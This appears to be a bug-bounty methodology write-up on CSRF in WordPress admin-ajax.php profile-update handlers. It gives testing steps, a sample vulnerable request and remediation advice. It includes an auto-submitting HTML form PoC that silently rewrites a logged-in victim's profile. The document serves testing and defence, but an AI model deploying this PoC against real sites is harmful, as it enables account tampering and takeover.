# CSRF on WordPress Profile Update via admin-ajax.php

WordPress `admin-ajax.php` dispatches to registered `wp_ajax_{action}` hooks. When profile update action omits `check_ajax_referer()`, any authenticated user's profile can be modified by visiting malicious page. P2 with ATO escalation when email or recovery fields are modifiable.

## Indicators

- Profile update POSTs to `wp-admin/admin-ajax.php` with `action` param
- No `_wpnonce` or nonce field in request body
- Removing/randomizing nonce still yields successful update
- Session cookies lack `SameSite=Strict`

## Exploitation Methodology

1. Log in as test user, navigate to profile settings.
2. Intercept profile update POST in Caido.
3. Identify `action` param value and editable fields.
4. Replay with nonce removed or randomized — success = CSRF protection absent.
5. Enumerate other `action` values across `admin-ajax.php` calls; each handler may independently lack protection.
6. Build auto-submitting HTML PoC.

## Example Requests

### Vulnerable profile update request

```http
POST /wp-admin/admin-ajax.php HTTP/1.1
Host: target.example.com
Content-Type: application/x-www-form-urlencoded
Cookie: wordpress_logged_in_<hash>=<session_value>

first_name=Attacker&last_name=Attacker&company=AttackerCorp&position=CEO&phone=1234567890&website=http%3A%2F%2Fattacker.example.com&country=US&address=Evil+St&city=Hacktown&zip=00000&action=account_personal
# No _wpnonce field — or nonce present but not validated server-side
```

### Server response (success)

```http
HTTP/1.1 200 OK
Content-Type: application/json

{"success":true}
```

## Validation

**CONFIRM:** Remove nonce param, replay via Caido Replay. `{"success":true}` with no nonce = unprotected.

**EXPLOIT:**

```html
<html>
<body>
<script>document.forms[0].submit();</script>
<form action="https://target.example.com/wp-admin/admin-ajax.php" method="POST">
  <input type="hidden" name="first_name" value="Attacker" />
  <input type="hidden" name="last_name" value="Attacker" />
  <input type="hidden" name="company" value="AttackerCorp" />
  <input type="hidden" name="position" value="CEO" />
  <input type="hidden" name="phone" value="1234567890" />
  <input type="hidden" name="website" value="http://attacker.example.com" />
  <input type="hidden" name="country" value="US" />
  <input type="hidden" name="address" value="Evil St" />
  <input type="hidden" name="city" value="Hacktown" />
  <input type="hidden" name="zip" value="00000" />
  <input type="hidden" name="action" value="account_personal" />
</form>
</body>
</html>
```

## Key Takeaways

- `admin-ajax.php` dispatches to many independent handlers — each must call `check_ajax_referer()`. Missing on any one handler = CSRF surface.
- Enumerate all `action=` values sent to `admin-ajax.php`; replay each without nonce.
- Email/password recovery fields modifiable → full ATO.
- Fix: `check_ajax_referer('action_nonce', '_wpnonce')` in every `wp_ajax_*` handler; `SameSite=Strict` or `SameSite=Lax` on session cookies.
